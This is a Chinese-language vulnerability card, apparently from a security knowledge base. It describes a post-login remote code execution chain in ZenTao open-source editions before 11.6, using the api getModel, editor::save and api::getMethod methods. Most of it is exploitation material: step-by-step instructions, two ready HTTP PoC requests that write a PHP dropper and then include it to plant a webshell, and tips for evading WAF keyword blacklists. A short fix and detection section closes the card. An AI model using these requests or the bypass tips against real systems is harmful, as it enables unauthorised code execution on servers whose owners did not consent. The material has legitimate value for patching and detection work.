---
id: web-php-file-inclusion-zentao-getmodel-editor-save-getmethod-include-rce
title: 禅道 <11.6 api getModel 越权调用任意 model 方法：editor::save 写文件 + api::getMethod include 代码执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: zentao-getmodel-arbitrary-model-call-include-rce
tags:
- php
- zentao
- file-inclusion
- arbitrary-file-write
- magic-method
- getmodel
- rce
- logic-flaw
cve: []
severity: critical
confidence: high
affected_versions: 禅道开源版 < 11.6
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V955
  verified_at: '2026-11-18T05:51:19+08:00'
  notes: 已对照原文4.2/图26-33核对：loadModule→api getModel(editor,save,filePath)→call_user_func_array→editor::save(file_put_contents)→getModel(api,getMethod,filePath)→getMethod(dirname/basename/class_exists→helper::import include)整条链与截图一致。修正：getModel片段改为源码实际写法 parse_str(str_replace(',','&',$params),$params) 后调用；editor::save的关键字处理按截图改为 str_ireplace($gibbedEvils,$evils,$fileContent)（空格变体还原为正常关键字，不删除file_put_contents），并重写'为什么要两步'的说明。affected_versions：原文4.2.3写<11.6、汇总表写<=11.6，保留<11.6并按4.2.3，差异已记录。dedup：与既有api/debug getMethod basename绕过卡入口/版本/链不同。未实际复现。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-zentao-getmodel-editor-save-getmethod-include-rce/
draft: false
kb_aliases:
- 禅道后台代码注入
- 禅道 getModel 越权调用
- ZenTao getModel editor save
- 禅道 api-getModel 任意方法
- editor save file_put_contents
- api getMethod include
---

## 一句话结论

禅道 11.6 之前的 `api` 模块 `getModel($moduleName,$methodName,$params)` 没有模块/方法白名单，直接 `$module = $this->loadModel($moduleName); call_user_func_array(array($module,$methodName), $params);`，普通权限用户（用户组 1-10）可越权调用 module 目录下任意 model 的任意方法。先调 `editor::save()` 用 `file_put_contents()` 写出可控内容文件（截图中对 `eval/exec` 等关键字只做空格拆分变体的还原，未过滤 `file_put_contents`），再调 `api::getMethod()` 经 `helper::import()` `include` 该文件，即形成后台任意文件写 + 文件包含的代码执行链。

## 原理

- **越权调用入口**：`module/api/control.php` 的 `getModel()`：
  ```php
  parse_str(str_replace(',', '&', $params), $params);
  $module = $this->loadModel($moduleName);
  $result = call_user_func_array(array($module, $methodName), $params);
  ```
  `$moduleName`、`$methodName`、`$params` 全部来自请求路径/参数；框架只校验当前用户能否访问 `api` 模块，不校验被调用 model/method 的权限，因此可调用任意模块的 model。
- **写文件**：`module/editor/model.php` 的 `save($filePath)`：`$fileContent = $this->post->fileContent;`；截图中可见 `$evils`（eval/exec/passthru/proc_open/shell_exec/system/$_/include/require/assert）与 `$gibbedEvils`（同样关键字的空格拆分变体），并执行 `str_ireplace($gibbedEvils, $evils, $fileContent)`——即把空格拆分的关键字还原为正常形式，而不会删除 `file_put_contents`、`fopen/fwrite` 等内容；随后 `file_put_contents($filePath, $fileContent)` 落盘，且 `$filePath` 完全可控。
- **包含执行**：`module/api/model.php` 的 `getMethod($filePath)` 计算 `$fileName = dirname($filePath)`、`$className = basename(dirname($filePath))`，随后 `if (!class_exists($className)) helper::import($fileName);`；`helper::import()` 中 `include $file;`。把上一步写出的文件路径传入，即在 `include` 时执行文件内容；后续 `ReflectionMethod` 即使报错也不影响已执行的代码。
- **为什么要两步**：第一步写出的文件落在 `include` 这类相对路径（不一定能被 Web 直接访问），且只写 `file_put_contents('../../www/aaa.php','<?php phpinfo();?>');` 这类 dropper；第二步用 `api::getMethod` 的 `include` 执行该文件，由 dropper 把真正的 webshell 写到 Web 目录。两步都通过同一次越权 `getModel` 完成。
- **版本前提**：受影响为开源版低于 11.6；攻击者只需普通登录账号（用户组 1-10），无需管理员。

## 触发条件

- 目标为禅道开源版 < 11.6，且已登录（普通权限账户即可）。
- `api` 模块 `getModel` 可路由访问；PHP 进程对目标写入路径有权限。
- `editor` 模块的 `save` 存在且可从 getModel 调用（模块文件在 module 目录下可被 `loadModel` 加载）。
- `file_put_contents` 等关键字未被 WAF/黑名单额外拦截。

## 利用步骤

1. 登录获取会话 Cookie `zentaosid`。
2. 第一步写文件：通过 `getModel` 调用 `editor::save`，`filePath` 指定写入路径（如 `include`），POST `fileContent` 设为只含 `file_put_contents('../../www/aaa.php','<?php phpinfo();?>');` 的 dropper PHP 代码。
3. 第二步包含执行：通过 `getModel` 调用 `api::getMethod`，`filePath` 指向第一步写出的文件（如 `include/1` 形式），`helper::import()` 的 `include` 执行其中的 `file_put_contents`，在 Web 目录生成真正的 webshell（`aaa.php`）。
4. 访问生成的 `aaa.php` 执行命令验证；测试后删除文件。

## PoC

第一步（写包含 `file_put_contents` 的文件，fileContent 在 POST body）：

```http
POST /zentao/api-getModel-editor-save-filePath=include.html HTTP/1.1
Host: <target>
Cookie: zentaosid=<普通用户会话>
Content-Type: application/x-www-form-urlencoded

fileContent=<%3Fphp file_put_contents('../../www/aaa.php','<%3Fphp phpinfo();%3F>');%3F>
```

第二步（包含执行）：

```http
GET /zentao/api-getModel-api-getMethod-filePath=include/1.html HTTP/1.1
Host: <target>
Cookie: zentaosid=<普通用户会话>
```

说明：请求路径按禅道 PATH_INFO 以 `-` 分段，`api-getModel-editor-save-filePath=...` 即 `moduleName=editor`、`methodName=save`、`params=filePath=...`；调试记录显示 `getModel` 收到的 `$params` 为 `{filePath => "include"}`、`editor::save` 的 `$filePath="include"`、`$fileContent` 来自 POST；第二步 `api::getMethod` 的 `$File="include/1"`、`helper::import("include")` 完成 include。具体路径段与文件名按目标版本微调。

## 变体与关联

- 变体：`getModel` 可调用任意 model 方法，除 `editor::save` 外还可寻找其他写入/危险方法；`$params` 用 `,` 分隔、`&` 替换后 `parse_str` 解析，可按方法签名构造参数。
- 变体：若目标另有 WAF/安全软件的关键字黑名单，可用大小写、拼接、替代函数（`fopen/fwrite`、`require_once` 等）绕过；也可写 `.user.ini`/配置等。
- 关联：同产品 `api::getMethod` 的 basename 绕过文件包含见 [[web-php-file-inclusion-zentao-api-debug-getmethod-basename-bypass]]；本卡是通过 `getModel` 越权调用写文件后再包含。
- 关联：同产品前台 SQLi 写 shell 见 [[web-generic-sqli-zentao-block-orderby-limit-into-outfile-webshell]]；管理员 repo 命令注入见 [[web-php-rce-zentao-repo-create-client-git-exec-cve-2020-7361]]。

## 检测与防御

- 修复：`getModel` 必须限制可调用的模块/方法白名单（或仅 debug 模式可用），并对调用者做目标方法级权限校验；升级到 11.6+。
- 修复：`editor::save` 的写入路径必须限制在指定目录内（realpath 校验），禁止写任意路径；内容过滤改为白名单/禁用动态代码能力，不能依赖关键字黑名单。
- 加固：`helper::import/include` 不要接受用户可控路径；`open_basedir` 限制可包含/写入范围；上传/临时目录禁止 PHP 执行。
- 检测：`m=api&f=getModel` 或 PATH_INFO `api-getModel-*` 请求；参数中出现 `editor-save`、`filePath`、`fileContent`；随后同会话访问 `files`/`include` 路径并出现 include 报错；Web 目录新增 PHP 文件。
